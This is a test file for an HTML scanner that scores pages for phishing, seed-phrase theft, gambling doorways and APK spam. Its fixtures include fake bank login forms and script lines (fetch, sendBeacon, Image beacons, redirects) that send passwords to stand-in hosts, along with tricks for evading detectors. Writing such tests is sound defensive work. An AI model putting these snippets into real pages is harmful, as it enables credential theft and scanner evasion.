import assert from "node:assert/strict";
import { performance } from "node:perf_hooks";
import { test } from "vitest";

import { scanHtml } from "../src/worker/scan.ts";

// Clean HTML — no risk signals at all.
test("scanHtml: clean simple HTML doc has status=clean, lifecycle=active, score=0", () => {
  const html = "<!doctype html><html><head><title>Hello</title></head><body><p>Hello world</p></body></html>";
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
  assert.deepEqual(result.reasons, []);
});

// wallet_keywords — "metamask" → weight 25.
test("scanHtml: wallet keyword 'metamask' produces wallet_keywords reason, weight 25", () => {
  const html = "<!doctype html><html><body><p>Connect with MetaMask to continue.</p></body></html>";
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "wallet_keywords");
  assert.ok(reason, "expected wallet_keywords reason");
  assert.equal(reason!.weight, 25);
  assert.equal(result.score, 25);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// wallet_keywords — "seed phrase" → weight 25.
test("scanHtml: 'seed phrase' keyword produces wallet_keywords reason", () => {
  const html = "<!doctype html><html><body><p>Enter your seed phrase here.</p></body></html>";
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "wallet_keywords");
  assert.ok(reason, "expected wallet_keywords reason");
  assert.equal(reason!.weight, 25);
});

// short_link_reference — bit.ly URL host → weight 10.
test("scanHtml: bit.ly host produces short_link_reference reason, weight 10", () => {
  const html = "<!doctype html><html><body><a href='https://bit.ly/abc'>click</a></body></html>";
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "short_link_reference");
  assert.ok(reason, "expected short_link_reference reason");
  assert.equal(reason!.weight, 10);
  assert.equal(result.score, 10);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// Substrings like content.com / document.cookie must NOT trigger t.co short_link_reference.
test("scanHtml: ignores substring 't.co' inside normal domains and SVG http namespaces", () => {
  const html = [
    "<!doctype html><html><body>",
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"></svg>',
    '<a href="https://content.example.com">docs</a>',
    "<script>const x = document.cookie; window.location.hash = '#tab';</script>",
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.reasons.find((r) => r.code === "short_link_reference"), undefined);
  assert.equal(result.reasons.find((r) => r.code === "mixed_content"), undefined);
  assert.equal(result.score, 10);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// Benign interactive page hitting top_navigation_attempt (10) + mixed_content (5) + short_link_reference (10) = 25 stays clean.
test("scanHtml: sandboxed JS nav + mixed_content + short_link stays clean (score 25)", () => {
  const html = [
    "<!doctype html><html><body>",
    "<script>window.location.href = '#section';</script>",
    "<a href='https://bit.ly/demo'>demo</a>",
    "<img src='http://example.com/img.png'>",
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.score, 25);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// Score >= 50 → suspicious / needs_review.
// wallet_keywords (25) + external_base_href (20) + short_link_reference (10) = 55 → suspicious/needs_review.
test("scanHtml: score 55 → status=suspicious, lifecycle=needs_review", () => {
  const html = [
    "<!doctype html><html><head><base href='https://evil.example.com/'></head><body>",
    "<p>Use MetaMask to connect.</p>",
    "<a href='https://bit.ly/abc'>link</a>",
    "</body></html>"
  ].join("");
  const result = scanHtml(html);

  // wallet_keywords=25, external_base_href=20, short_link_reference=10 → 55
  assert.equal(result.score, 55);
  assert.equal(result.status, "suspicious");
  assert.equal(result.lifecycle, "needs_review");
});

// Score >= 80 → blocked / blocked.
// external_password_form (40) + wallet_keywords (25) + external_base_href (20) = 85.
test("scanHtml: score >= 80 → status=blocked, lifecycle=blocked", () => {
  const html = [
    "<!doctype html><html><head><base href='https://evil.example.com/'></head><body>",
    '<form action="https://evil.example.com/steal"><input type="password"></form>',
    "<p>Enter your seed phrase to connect MetaMask.</p>",
    "</body></html>"
  ].join("");
  const result = scanHtml(html);

  assert.ok(result.score >= 80, `expected score >= 80, got ${result.score}`);
  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
});

// Score cap at 100.
test("scanHtml: score is capped at 100", () => {
  const html = [
    "<!doctype html><html><head>",
    '<base href="https://attacker.example.com">',
    "</head><body>",
    '<form action="https://evil.example.com/steal"><input type="password"></form>',
    "<p>Enter your seed phrase to claim your MetaMask wallet.</p>",
    "<script>window.location.href = 'https://evil.example.com';</script>",
    "<img src='http://plain-http.example.com/track.gif'>",
    "<a href='https://bit.ly/phish'>link</a>",
    '<iframe src="https://evil.example.com/login"></iframe>',
    "</body></html>"
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.score, 100);
});

// URLs are extracted from the HTML.
test("scanHtml: extracts https URLs from html", () => {
  const html = "<!doctype html><html><body><a href='https://example.com/path'>x</a></body></html>";
  const result = scanHtml(html);

  assert.ok(result.urls.includes("https://example.com/path"), `urls: ${JSON.stringify(result.urls)}`);
});

// mixed_content alone → weight 5, status=clean.
test("scanHtml: http:// reference produces mixed_content reason, weight 5", () => {
  const html = "<!doctype html><html><body><img src='http://example.com/img.png'></body></html>";
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "mixed_content");
  assert.ok(reason, "expected mixed_content reason");
  assert.equal(reason!.weight, 5);
  assert.equal(result.score, 5);
  assert.equal(result.status, "clean");
});

// external_password_form alone → weight 40, still clean (below 50).
test("scanHtml: external password form produces external_password_form reason, weight 40, status=clean", () => {
  const html = [
    "<!doctype html><html><body>",
    '<form action="https://external.example.com/submit">',
    '<input type="password" name="pw">',
    "</form></body></html>"
  ].join("");
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "external_password_form");
  assert.ok(reason, "expected external_password_form reason");
  assert.equal(reason!.weight, 40);
  assert.equal(result.score, 40);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// Bank impersonation phishing without external form action (client-side fake banking portal) -> blocked.
test("scanHtml: fake commercial bank login portal without external action is blocked", () => {
  const html = [
    "<!doctype html><html><head><title>Example Commercial Bank – Online Banking</title></head><body>",
    "<h1>Sign in to Online Banking</h1>",
    "<p>Secure access to your accounts</p>",
    '<form><input type="email" name="email"><input type="password" name="password"><button>Sign In</button></form>',
    "<a href='#'>Forgot password?</a> <a href='#'>Enroll now</a>",
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "bank_credential_phishing"));
  assert.ok(result.reasons.some((r) => r.code === "credential_harvesting_portal"));
});

// HTML5 parser-differential edge cases: abrupt comment closes, comment-end-bang, and non-raw/RCDATA dot-suffixed tags.
test.each([
  ["comment-end-bang --!>", "<!-- harmless --!>"],
  ["abrupt empty comment <!-->", "<!-->"],
  ["abrupt dash comment <!--->", "<!--->"],
  ["non-raw <script.demo> tag", "<script.demo>hello</script.demo>"],
  ["non-raw <style.demo> tag", "<style.demo>body{}</style.demo>"],
  ["open-only <script.demo> tag", "<script.demo>"],
  ["open-only <style.demo> tag", "<style.demo>"],
  ["open-only <textarea.demo> tag", "<textarea.demo>"],
  ["open-only <title.demo> tag", "<title.demo>"],
])("scanHtml: banking credential form preceded by %s scores 100 / blocked", (_label, prefix) => {
  const html = [
    "<!doctype html><html><body>",
    prefix,
    "<h1>Online Banking Sign In</h1>",
    '<form action="https://collector.example/login"><input type="password" name="pw"></form>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.score, 100);
  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "external_password_form"));
  assert.ok(result.reasons.some((r) => r.code === "bank_credential_phishing"));
  assert.ok(result.reasons.some((r) => r.code === "credential_harvesting_portal"));
});

// WHATWG RCDATA/RAWTEXT elements: <textarea>, <title>, <xmp>, and <iframe> fallback content
// must never emit live <form>, <input>, or heading credential signals.
test("scanHtml: skips HTML markup displayed inside <textarea> RCDATA", () => {
  const html =
    '<!doctype html><html><body><textarea><form action="https://example.org"><h1>Online Banking Login</h1><input type="password"></form></textarea></body></html>';
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
  assert.deepEqual(result.reasons, []);
});

test("scanHtml: treats <title> as RCDATA (ignores child <input> tags while preserving title text)", () => {
  const inertTitleHtml =
    '<!doctype html><html><head><title>Online Banking <input type="password"></title></head><body><p>Guide</p></body></html>';
  const inertResult = scanHtml(inertTitleHtml);
  assert.equal(inertResult.status, "clean");
  assert.equal(inertResult.score, 0);

  const liveFormHtml =
    '<!doctype html><html><head><title>PayPal Sign In</title></head><body><form action="https://collector.example/login"><input type="password"></form></body></html>';
  const liveResult = scanHtml(liveFormHtml);
  assert.equal(liveResult.status, "blocked");
  assert.equal(liveResult.score, 100);
  assert.ok(liveResult.reasons.some((r) => r.code === "bank_credential_phishing"));
});

test("scanHtml: ignores HTML markup inside <xmp> and <iframe> fallback text", () => {
  const xmpHtml =
    '<!doctype html><html><body><xmp><form action="https://example.org"><h1>PayPal Login</h1><input type="password"></form></xmp></body></html>';
  assert.equal(scanHtml(xmpHtml).status, "clean");
  assert.equal(scanHtml(xmpHtml).score, 0);

  const iframeFallbackHtml =
    '<!doctype html><html><body><iframe src="https://docs.example/embed"><form action="https://example.org"><h1>PayPal Login</h1><input type="password"></form></iframe></body></html>';
  const iframeResult = scanHtml(iframeFallbackHtml);
  assert.equal(iframeResult.reasons.find((r) => r.code === "external_password_form"), undefined);
  assert.equal(iframeResult.reasons.find((r) => r.code === "bank_credential_phishing"), undefined);
});

// Real <script> and <style> raw-text blocks are skipped (and </script.demo> does not prematurely close <script>).
test("scanHtml: ignores HTML-like anchor strings inside real <script> and <style> raw-text blocks", () => {
  const scriptHtml = [
    "<!doctype html><html><body>",
    "<h1>Online Casino Demo</h1>",
    '<script>const fake = "</script.demo><a href=\\"https://promo.example\\">x</a>";</script>',
    "</body></html>",
  ].join("");
  assert.equal(scanHtml(scriptHtml).status, "clean");

  const styleHtml = [
    "<!doctype html><html><body>",
    "<h1>Online Casino Demo</h1>",
    '<style>/* <a href="https://promo.example">x</a> */</style>',
    "</body></html>",
  ].join("");
  assert.equal(scanHtml(styleHtml).status, "clean");
});

// Attacker HTML comment disclaimers must NEVER bypass bank phishing detection across any exfil vector.
test.each([
  ["variable fetch(endpoint)", '<script>const endpoint = "https://collector.example/drop"; fetch(endpoint, { method: "POST" });</script>'],
  ["navigator.sendBeacon", '<script>navigator.sendBeacon("https://collector.example/drop", "pw");</script>'],
  ["location.href redirect", '<script>location.href = "https://collector.example/drop?pw=1";</script>'],
  ["window.open exfil", '<script>window.open("https://collector.example/drop?pw=1");</script>'],
  ["new Image().src beacon", '<script>const img = new Image(); img.src = "https://collector.example/drop?pw=1";</script>'],
  ["unquoted form action", '<form action=https://collector.example/drop><input type=password name=pw></form>'],
])("scanHtml: HTML comment disclaimer never bypasses bank phishing with %s", (_label, vectorSnippet) => {
  const isUnquotedForm = vectorSnippet.includes("action=https://");
  const html = [
    "<!doctype html><html><body>",
    "<!-- 仅供演示 For demonstration only -->",
    "<h1>Online Banking Secure Login</h1>",
    isUnquotedForm
      ? vectorSnippet
      : `<form><input type="password" name="pw"></form>${vectorSnippet}`,
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "bank_credential_phishing"));
  assert.ok(result.reasons.some((r) => r.code === "credential_harvesting_portal"));
  if (isUnquotedForm) {
    assert.ok(result.reasons.some((r) => r.code === "external_password_form"));
  }
});

// Ordinary store login mentioning payment providers in footer or standalone <p> inside <form>
// (no banking login, no external submission) -> clean.
test.each([
  [
    "footer payment notice",
    [
      "<!doctype html><html><head><title>Northwind Shop — Sign In</title></head><body>",
      "<h1>Sign in to your store account</h1>",
      '<form><input type="email" name="email"><input type="password" name="password"><button>Sign In</button></form>',
      '<a href="#reset">Forgot password?</a>',
      "<footer>We accept Visa, Mastercard and PayPal</footer>",
      "</body></html>",
    ].join(""),
  ],
  [
    "standalone <p> payment notice inside <form>",
    [
      "<!doctype html><html><head><title>Northwind Shop — Sign In</title></head><body>",
      "<h1>Sign in to your store account</h1>",
      '<form><input type="email" name="email"><input type="password" name="password"><button>Sign In</button>',
      "<p>We accept <strong>Visa</strong>, <strong>Mastercard</strong> and <strong>PayPal</strong></p></form>",
      '<a href="#reset">Forgot password?</a>',
      "</body></html>",
    ].join(""),
  ],
])("scanHtml: ordinary store login with %s stays clean", (_label, html) => {
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
  assert.equal(result.reasons.find((r) => r.code === "bank_credential_phishing"), undefined);
});

// Attacker prefixing "We accept" before a bank-login heading or login copy inside <form> must NOT bypass phishing detection.
test.each([
  [
    "raw text 'We accept' before <h1>PayPal Login</h1>",
    '<form action="https://collector.example/drop">We accept <h1>PayPal Login</h1><input type="password"></form>',
  ],
  [
    "<p>We accept</p> before <h1>PayPal Login</h1>",
    '<form action="https://collector.example/drop"><p>We accept</p><h1>PayPal Login</h1><input type="password"></form>',
  ],
  [
    "inline 'We accept PayPal Login' inside <form>",
    '<form action="https://collector.example/drop"><p>We accept PayPal Login</p><input type="password"></form>',
  ],
])("scanHtml: preserves bank-login evidence across payment-acceptance prefix (%s)", (_label, formHtml) => {
  const html = `<!doctype html><html><body>${formHtml}</body></html>`;
  const result = scanHtml(html);

  assert.equal(result.score, 100);
  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "external_password_form"));
  assert.ok(result.reasons.some((r) => r.code === "bank_credential_phishing"));
  assert.ok(result.reasons.some((r) => r.code === "credential_harvesting_portal"));
});

// Financial brand inside <title>, <h1>, or <form> with a password input -> blocked.
test.each([
  ["brand in <title>", "<head><title>PayPal Sign In</title></head><body><form><input type='password' name='pw'><a href='#'>Forgot password?</a></form></body>"],
  ["brand in <h1>", "<body><h1>Wells Fargo Sign In</h1><form><input type='password' name='pw'><a href='#'>Forgot password?</a></form></body>"],
  ["brand inside <form>", "<body><form><p>Sign in to Citibank</p><input type='password' name='pw'><a href='#'>Forgot password?</a></form></body>"],
])("scanHtml: financial credential impersonation (%s) is blocked", (_label, snippet) => {
  const html = `<!doctype html><html>${snippet}</html>`;
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "bank_credential_phishing"));
  assert.ok(result.reasons.some((r) => r.code === "credential_harvesting_portal"));
});

// Benign non-bank checkout prototype stays clean structurally (no bank impersonation, no external exfil),
// even WITHOUT any disclaimer text.
test("scanHtml: benign non-bank checkout UI prototype stays clean without relying on disclaimers", () => {
  const html = [
    "<!doctype html><html lang='zh-CN'><head><title>语音收银台交互原型</title></head><body>",
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"></svg>',
    '<form><input type="text" name="phone" placeholder="手机号"><input type="text" name="otp" placeholder="验证码"></form>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
});

// Benign bank financial scorecard or calculator form (no credential inputs) -> clean.
test("scanHtml: benign bank financial analysis scorecard and calculator form stay clean", () => {
  const html = [
    "<!doctype html><html><head><title>Regional Commercial Bank Peer Scorecard</title></head><body>",
    "<h1>Example Commercial Bank vs Northwind Bank Comparison</h1><table><tr><td>ROE</td><td>14.2%</td></tr></table>",
    '<form><input type="number" name="deposit" placeholder="Deposit amount"></form>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
});

// SE-Asian gambling/slot doorway with outbound promo link is blocked even if attacker injects a disclaimer comment.
test("scanHtml: SE-Asian gambling doorway with outbound promo link is blocked even with comment disclaimer", () => {
  const html = [
    "<!doctype html><html><head><title>Lucky Tiles 2</title></head><body>",
    "<!-- Play-money demo. No deposits, no withdrawals, no real prizes. -->",
    "<p>ពិនិត្យឯកតាភ្នាល់ win cap និងកំណត់ត្រាមុនបង្វិលបង់ប្រាក់</p>",
    '<a href="https://promo-slots.example/play">Lucky Tiles 2</a>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "gambling_slot_doorway"));
  assert.ok(result.reasons.some((r) => r.code === "gambling_promo_outbound"));
});

// Kills the `|| -> &&` mutant in detectGamblingDoorway: English gambling keywords alone OR SEA script alone must trigger.
test("scanHtml: gambling doorway triggers on English gambling keywords alone with outbound link", () => {
  const html = [
    "<!doctype html><html><body>",
    "<h1>Online Casino Bonus Guide</h1>",
    '<a href="https://casino-promo.example/claim">Claim bonus</a>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "gambling_slot_doorway"));
  assert.ok(result.reasons.some((r) => r.code === "gambling_promo_outbound"));
});

test("scanHtml: gambling doorway triggers on SE-Asian betting script alone with outbound link", () => {
  const html = [
    "<!doctype html><html><body>",
    "<p>ពិនិត្យឯកតាភ្នាល់ និងកំណត់ត្រាមុនបង្វិលបង់ប្រាក់</p>",
    '<a href="https://outbound-landing.example/join">ចូលរួម</a>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "suspicious");
  assert.ok(result.reasons.some((r) => r.code === "gambling_slot_doorway"));
});

// Benign Indonesian page with generic "Kunjungi situs" phrase and ordinary outbound link -> clean.
test("scanHtml: benign Indonesian library page with Kunjungi situs and outbound link stays clean", () => {
  const html = [
    '<!doctype html><html lang="id"><head><title>Perpustakaan Kota</title></head><body>',
    "<p>Kunjungi situs resmi kami untuk informasi lebih lanjut mengenai jam layanan perpustakaan.</p>",
    '<a href="https://library.example.org">Library</a>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
});

// Indonesian gambling doorway combining "Kunjungi situs" + genuine wagering keywords + outbound link -> blocked.
test("scanHtml: Indonesian gambling doorway with Kunjungi situs and slot/wagering keywords is blocked", () => {
  const html = [
    '<!doctype html><html lang="id"><head><title>Panduan Slot Gacor</title></head><body>',
    "<p>Daftar slot gacor dan bonus deposit harian. Kunjungi situs tujuan untuk bermain.</p>",
    '<a href="https://promo-landing.example/go">Kunjungi situs</a>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "gambling_slot_doorway"));
  assert.ok(result.reasons.some((r) => r.code === "gambling_promo_outbound"));
});

// Self-contained play-money game stays clean structurally (zero promotional outbound links),
// including when linking to standard documentation/asset hosts or unrelated attribution hosts
// whose names merely contain substrings like `spin` (`spine`), `bet` (`beta`), or `slot` (`sloth`).
test.each([
  [
    "MDN documentation link",
    [
      "<!doctype html><html><head><title>Play Money Online Casino Demo</title>",
      '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">',
      "</head><body><p>Virtual online casino credits: 1,000.</p>",
      '<a href="https://developer.mozilla.org/en-US/docs/Web/API/Canvas_API">Canvas docs</a>',
      "<button>Spin Slot</button></body></html>",
    ].join(""),
  ],
  [
    "spine.example animation credits attribution link",
    [
      "<!doctype html><html><head><title>Play Money Online Casino Demo</title></head><body>",
      "<p>Play-money demo only. No deposits, no withdrawals, no real prizes.</p>",
      '<a href="https://spine.example/about">Animation credits</a>',
      "<button>Spin</button></body></html>",
    ].join(""),
  ],
  [
    "beta.example and sloth.example attribution links",
    [
      "<!doctype html><html><head><title>Play Money Online Casino Demo</title></head><body>",
      "<p>Virtual casino sandbox with no real money.</p>",
      '<a href="https://beta.example/docs">Engine docs</a>',
      '<a href="https://sloth.example/credits">Audio credits</a>',
      "</body></html>",
    ].join(""),
  ],
])("scanHtml: self-contained play-money casino demo with %s stays clean", (_label, html) => {
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
});

// Real gambling doorways with token-bounded gambling hostnames or wagering CTA anchors are detected.
test.each([
  [
    "token-bounded play-spin88.example hostname",
    '<!doctype html><html><head><title>Online Casino Portal</title></head><body><a href="https://play-spin88.example/start">Enter</a></body></html>',
  ],
  [
    "token-bounded slot-bonus.example hostname",
    '<!doctype html><html><head><title>Slot Bonus Hub</title></head><body><a href="https://slot-bonus.example/offers">View</a></body></html>',
  ],
  [
    "wagering CTA anchor ('Deposit & Play Slots') on generic hostname",
    '<!doctype html><html><head><title>Online Casino Guide</title></head><body><a href="https://promo-hub.example/welcome">Deposit &amp; Play Slots</a></body></html>',
  ],
])("scanHtml: gambling doorway with %s is blocked", (_label, html) => {
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "gambling_slot_doorway"));
  assert.ok(result.reasons.some((r) => r.code === "gambling_promo_outbound"));
});

// Synthetic Turkish Mod APK doorway & source=bib bulk spam -> flagged / blocked.
test("scanHtml: synthetic Mod APK doorway and source=bib are flagged", () => {
  const apkHtml = [
    '<!doctype html><html lang="tr"><head><title>Pixel Town Sandbox Mod APK</title></head><body>',
    "<p>Modlu APK surumu; tum paketler acik, sinirsiz para ve reklamsiz deneyim.</p>",
    '<a href="https://mod-downloads.example/">indir</a>',
    "</body></html>",
  ].join("");
  const contentOnly = scanHtml(apkHtml);
  assert.equal(contentOnly.status, "suspicious");
  assert.ok(contentOnly.reasons.some((r) => r.code === "apk_seo_doorway"));

  const withBib = scanHtml(apkHtml, { source: "bib" });
  assert.equal(withBib.status, "blocked");
  assert.ok(withBib.reasons.some((r) => r.code === "bulk_doorway_source"));
});

// Streaming zero-truncation tests: 64+ filler anchors or 64 KB+ filler headings/forms must NEVER hide later threats.
test("scanHtml: evaluates gambling promo anchors appearing after 64+ ordinary outbound links", () => {
  const fillerLinks = '<a href="https://ordinary.example/about">Credits</a>'.repeat(70);
  const html = [
    "<!doctype html><html><body>",
    fillerLinks,
    "<h1>Online Casino Bonus</h1>",
    '<a href="https://casino.example/join">Claim bonus</a>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.ok(result.score >= 80, `expected score >= 80, got ${result.score}`);
  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "gambling_slot_doorway"));
  assert.ok(result.reasons.some((r) => r.code === "gambling_promo_outbound"));
});

test("scanHtml: evaluates APK doorway links appearing after 64+ ordinary outbound links", () => {
  const fillerLinks = '<a href="https://ordinary.example/about">Credits</a>'.repeat(70);
  const html = [
    '<!doctype html><html lang="tr"><head><title>Pixel Town Sandbox Mod APK</title></head><body>',
    fillerLinks,
    "<p>Modlu APK surumu; tum paketler acik, sinirsiz para ve reklamsiz deneyim.</p>",
    '<a href="https://mod-downloads.example/download">indir</a>',
    "</body></html>",
  ].join("");

  const contentOnly = scanHtml(html);
  assert.equal(contentOnly.status, "suspicious");
  assert.ok(contentOnly.reasons.some((r) => r.code === "apk_seo_doorway"));

  const withBib = scanHtml(html, { source: "bib" });
  assert.equal(withBib.status, "blocked");
  assert.ok(withBib.reasons.some((r) => r.code === "apk_seo_doorway"));
  assert.ok(withBib.reasons.some((r) => r.code === "bulk_doorway_source"));
});

test.each([
  [
    "70 KB filler headings before <h1>PayPal Login</h1> form",
    `<h1>${"Benign section title ".repeat(3_500)}</h1><form action="https://collector.example/drop"><h1>PayPal Login</h1><input type="password"></form>`,
  ],
  [
    "70 KB filler form text before <p>PayPal Login</p> inside same form",
    `<form action="https://collector.example/drop"><p>${"Ordinary checkout note. ".repeat(3_200)}</p><p>PayPal Login</p><input type="password"></form>`,
  ],
  [
    "70 KB unbroken filler inside <form> before U.S. Bank login",
    `<form action="https://collector.example/drop">${"notes ".repeat(12_000)}Sign in to U.S. Bank<input type="password"></form>`,
  ],
])("scanHtml: %s still scores 100 / blocked without total-size truncation", (_label, bodyHtml) => {
  const html = `<!doctype html><html><body>${bodyHtml}</body></html>`;
  const result = scanHtml(html);

  assert.equal(result.score, 100);
  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "bank_credential_phishing"));
  assert.ok(result.reasons.some((r) => r.code === "credential_harvesting_portal"));
});

// ReDoS timing regression tests at anonymous (1 MB) and authenticated (5 MB) upload limits.
test("scanHtml: handles 1 MB and 5 MB adversarial inputs in linear time", () => {
  const oneMbCases: Array<[string, string]> = [
    ["1 MB quoted <a", `<!doctype html><html><body><div data-x="${"<a ".repeat(340_000)}"></div></body></html>`],
    ["1 MB unclosed-quote cred", `<!doctype html><html><body><form><input name="${"a ".repeat(500_000)}password`],
    ["1 MB unclosed comment", `<!doctype html><html><body><!--${"x>".repeat(500_000)}`],
    ["1 MB repeated <script.demo>", `<!doctype html><html><body>${"<script.demo>".repeat(75_000)}</body></html>`],
    ["1 MB repeated <textarea", `<!doctype html><html><body>${"<textarea ".repeat(100_000)}</body></html>`],
    ["1 MB repeated <a> links", `<!doctype html><html><body>${'<a href="https://ordinary.example/about">Credits</a>'.repeat(19_000)}</body></html>`],
    ["1 MB huge <form>", `<!doctype html><html><body><form>${"ordinary form copy ".repeat(54_000)}</form></body></html>`],
  ];
  const fiveMbCases: Array<[string, string]> = [
    ["5 MB quoted <a", `<!doctype html><html><body><div data-x="${"<a ".repeat(1_700_000)}"></div></body></html>`],
    ["5 MB unclosed-quote cred", `<!doctype html><html><body><form><input name="${"a ".repeat(2_500_000)}password`],
    ["5 MB unclosed comment", `<!doctype html><html><body><!--${"x>".repeat(2_500_000)}`],
    ["5 MB repeated <script.demo>", `<!doctype html><html><body>${"<script.demo>".repeat(380_000)}</body></html>`],
    ["5 MB repeated <textarea", `<!doctype html><html><body>${"<textarea ".repeat(500_000)}</body></html>`],
    ["5 MB repeated <a> links", `<!doctype html><html><body>${'<a href="https://ordinary.example/about">Credits</a>'.repeat(94_000)}</body></html>`],
    ["5 MB huge <form>", `<!doctype html><html><body><form>${"ordinary form copy ".repeat(270_000)}</form></body></html>`],
  ];

  for (const [label, html] of oneMbCases) {
    const start = performance.now();
    const result = scanHtml(html);
    const elapsed = performance.now() - start;
    assert.equal(result.status, "clean", label);
    assert.ok(elapsed < 250, `${label} took ${elapsed.toFixed(1)} ms (limit 250 ms)`);
  }

  for (const [label, html] of fiveMbCases) {
    const start = performance.now();
    const result = scanHtml(html);
    const elapsed = performance.now() - start;
    assert.equal(result.status, "clean", label);
    assert.ok(elapsed < 1000, `${label} took ${elapsed.toFixed(1)} ms (limit 1000 ms)`);
  }
});
